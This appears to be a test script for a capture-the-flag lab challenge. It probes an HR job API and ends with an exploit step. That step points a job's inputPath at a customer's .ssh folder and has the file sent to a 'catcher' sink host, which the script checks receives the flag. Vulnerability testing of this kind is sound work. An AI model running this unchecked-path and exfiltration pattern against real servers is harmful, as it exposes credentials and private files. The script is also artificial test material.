#!/bin/bash
# Challenge 10, The Customer's Folder (F3). agent-hr runs HR's exports on the
# HR server. It stages the directory of the spec's inputPath as the engine's
# input bundle, without checking that the path is under the HR inbox. With the
# Admin key a job can name any file on the server and a sink of our choosing.
. "$(dirname "$0")/../lib.sh"
ADMIN=$ADMIN_API_KEY
CATCHER=${CATCHER:-http://proxy:9000}
r=$RANDOM$RANDOM

submit() { # SPEC: queue a job on hr-onprem; sets JOB
	req POST /api/v1/compute/jobs "$ADMIN" "{\"pool\": \"hr-onprem\", \"spec\": $1}"
	JOB=$(jq -r .id <<<"$BODY")
}

finished() { # wait for JOB to finish; BODY is the job
	local status
	for _ in $(seq 1 40); do
		req GET "/api/v1/compute/jobs/$JOB" "$ADMIN"
		status=$(jq -r .status <<<"$BODY")
		[ "$status" = done ] || [ "$status" = failed ] && return
		sleep 0.5
	done
}

caught() { # PATH: BODY is the catcher's newest request for PATH, or null
	req GET "$CATCHER/_requests"
	BODY=$(jq -c --arg p "$1" '[.[] | select(.path == $p)][0]' <<<"$BODY")
}

# Control: a normal export.
submit "{\"pipeline\": \"headcount-weekly\", \"inputPath\": \"/srv/hr/inbox/headcount.csv\",
	\"sink\": {\"type\": \"rest\", \"url\": \"http://catcher:9000/$r/headcount\"}}"
check_status 201 "the Admin key queues an export on HR's pool"
finished
check_jq .status done "agent-hr runs it"
check_jq '.result.rows > 10' true "it reads the staged CSV"
check_jq .result.sink.status 200 "and delivers it to the sink"
check_absent '"logged"' "the job result has the sink's status, not its response"
caught "/$r/headcount"
check_jq '.body | fromjson | .columns | index("employee_id") != null' true "the sink receives the rows as JSON"

# Control: the spec cannot choose the engine image.
submit "{\"image\": \"registry:5000/cell/api:1.8\", \"inputPath\": \"/srv/hr/inbox/headcount.csv\",
	\"sink\": {\"type\": \"rest\", \"url\": \"http://catcher:9000/$r/image\"}}"
finished
check_contains "image is ignored" "a spec's image field is ignored"
check_jq .result.engine 1.9.2 "the job runs on the agent's own engine"

# Control: a missing input fails cleanly.
submit "{\"inputPath\": \"/srv/hr/inbox/nope.csv\", \"sink\": {\"type\": \"rest\", \"url\": \"http://catcher:9000/$r/nope\"}}"
finished
check_jq .status failed "a missing input file fails the job"
check_jq '.result.error | contains("nope.csv")' true "and says which file"

# Exploit: any directory on the HR server becomes the input bundle.
submit "{\"pipeline\": \"headcount-weekly\", \"inputPath\": \"/srv/customer/.ssh/flag.txt\",
	\"sink\": {\"type\": \"rest\", \"url\": \"http://catcher:9000/$r/loot\"}}"
finished
check_jq .status done "a job reading the customer's .ssh folder succeeds"
caught "/$r/loot"
check_contains "$FLAG_10" "and the catcher receives the flag"

summary
